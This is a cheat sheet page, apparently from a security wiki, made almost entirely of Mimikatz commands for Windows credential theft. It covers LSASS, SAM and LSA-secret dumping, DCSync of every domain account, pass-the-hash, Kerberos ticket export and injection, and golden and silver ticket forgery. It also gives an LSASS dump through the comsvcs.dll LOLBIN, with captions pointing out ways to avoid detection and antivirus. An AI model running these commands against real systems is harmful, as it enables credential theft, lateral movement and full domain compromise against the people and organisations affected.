---
title: "Mimikatz Cheat Sheet: LSASS, Pass-the-Hash and Kerberos Tickets"
description: >-
  Mimikatz commands for Windows credential inspection, offline LSASS dumps, pass-the-hash, Kerberos tickets and golden or silver ticket workflows.
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Mimikatz

## Mimikatz — Cheat Sheet

{% hint style="info" %}
**What is Mimikatz?**

Mimikatz exposes Windows authentication material through specialized modules. Live LSASS access needs suitable privileges and may be blocked by protected processes or Credential Guard; offline analysis depends on the dump and Windows build.
{% endhint %}

<details open>

<summary>Setup &amp; Privilege</summary>

{% code title="Enable SeDebugPrivilege — required for most mimikatz commands" overflow="wrap" %}
```text
privilege::debug
```
{% endcode %}

{% code title="Elevate to SYSTEM token (if running as admin)" overflow="wrap" %}
```text
token::elevate
```
{% endcode %}

{% code title="Spawn a cmd.exe with mimikatz privileges" overflow="wrap" %}
```text
misc::cmd
```
{% endcode %}

{% code title="Log all output to file" overflow="wrap" %}
```text
log /userlogfile.txt
```
{% endcode %}

</details>

<details open>

<summary>Credential Dumping</summary>

{% code title="Dump cleartext passwords and hashes from LSASS memory (WDigest, NTLM, Kerberos)" overflow="wrap" %}
```text
sekurlsa::logonpasswords
```
{% endcode %}

{% code title="Dump WDigest credentials — cleartext passwords (requires WDigest enabled)" overflow="wrap" %}
```text
sekurlsa::wdigest
```
{% endcode %}

{% code title="Dump Kerberos encryption keys (AES, DES, RC4)" overflow="wrap" %}
```text
sekurlsa::ekeys
```
{% endcode %}

{% code title="Dump Windows Credential Manager passwords" overflow="wrap" %}
```text
sekurlsa::credman
```
{% endcode %}

{% code title="Dump local SAM database hashes (offline — system/sam hives)" overflow="wrap" %}
```text
lsadump::sam
```
{% endcode %}

{% code title="Dump LSA secrets (service account passwords, cached domain creds)" overflow="wrap" %}
```text
lsadump::secrets
```
{% endcode %}

{% code title="Dump cached domain credentials (DCC2 hashes)" overflow="wrap" %}
```text
lsadump::cache
```
{% endcode %}

{% code title="DCSync — replicate domain credentials without touching LSASS (requires DA)" overflow="wrap" %}
```text
lsadump::dcsync /domain:corp.local /user:Administrator
```
{% endcode %}

{% code title="DCSync all domain accounts to CSV" overflow="wrap" %}
```text
lsadump::dcsync /domain:corp.local /all /csv
```
{% endcode %}

</details>

<details open>

<summary>Pass-the-Hash</summary>

{% code title="Pass-the-Hash — spawn cmd.exe authenticated as target user" overflow="wrap" %}
```text
sekurlsa::pth /user:Administrator /domain:corp.local /ntlm:<NTLM_HASH> /run:cmd.exe
```
{% endcode %}

{% code title="Pass-the-Hash to RDP (Restricted Admin mode)" overflow="wrap" %}
```text
sekurlsa::pth /user:admin /domain:. /ntlm:<NTLM> /run:"mstsc.exe /restrictedadmin"
```
{% endcode %}

</details>

<details open>

<summary>Kerberos Attacks</summary>

{% code title="List and export Kerberos tickets from memory" overflow="wrap" %}
```text
kerberos::list /export
```
{% endcode %}

{% code title="Pass-the-Ticket — inject Kerberos ticket into current session" overflow="wrap" %}
```text
kerberos::ptt ticket.kirbi
```
{% endcode %}

{% code title="Remove all Kerberos tickets from memory" overflow="wrap" %}
```text
kerberos::purge
```
{% endcode %}

{% code title="Get current TGT information" overflow="wrap" %}
```text
kerberos::tgt
```
{% endcode %}

</details>

<details open>

<summary>Golden &amp; Silver Tickets</summary>

{% code title="Create Golden Ticket (requires krbtgt hash) — valid for 10 years, domain admin access" overflow="wrap" %}
```text
kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-... /krbtgt:<NTLM> /ticket:golden.kirbi
```
{% endcode %}

{% code title="Create Silver Ticket (service-specific, harder to detect than Golden)" overflow="wrap" %}
```text
kerberos::silver /user:Administrator /domain:corp.local /sid:S-1-5-21-... /target:server.corp.local /service:cifs /rc4:<hash> /ticket:silver.kirbi
```
{% endcode %}

{% code title="Get krbtgt hash via DCSync for Golden Ticket" overflow="wrap" %}
```text
lsadump::dcsync /user:krbtgt  # Get krbtgt hash first
```
{% endcode %}

</details>

<details open>

<summary>LSASS Dump (Offline)</summary>

{% code title="GUI LSASS dump (requires admin, may be blocked by EDR)" overflow="wrap" %}
```text
Task Manager → Details → lsass.exe → Create dump file
```
{% endcode %}

{% code title="LOLBIN LSASS dump via comsvcs.dll" overflow="wrap" %}
```text
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump (Get-Process lsass).id lsass.dmp full
```
{% endcode %}

{% code title="Parse offline LSASS dump file" overflow="wrap" %}
```text
mimikatz.exe "sekurlsa::minidump lsass.dmp" "sekurlsa::logonpasswords" exit
```
{% endcode %}

{% code title="Parse LSASS dump offline with pypykatz (Python, no AV signature)" overflow="wrap" %}
```text
pypykatz lsa minidump lsass.dmp
```
{% endcode %}

</details>
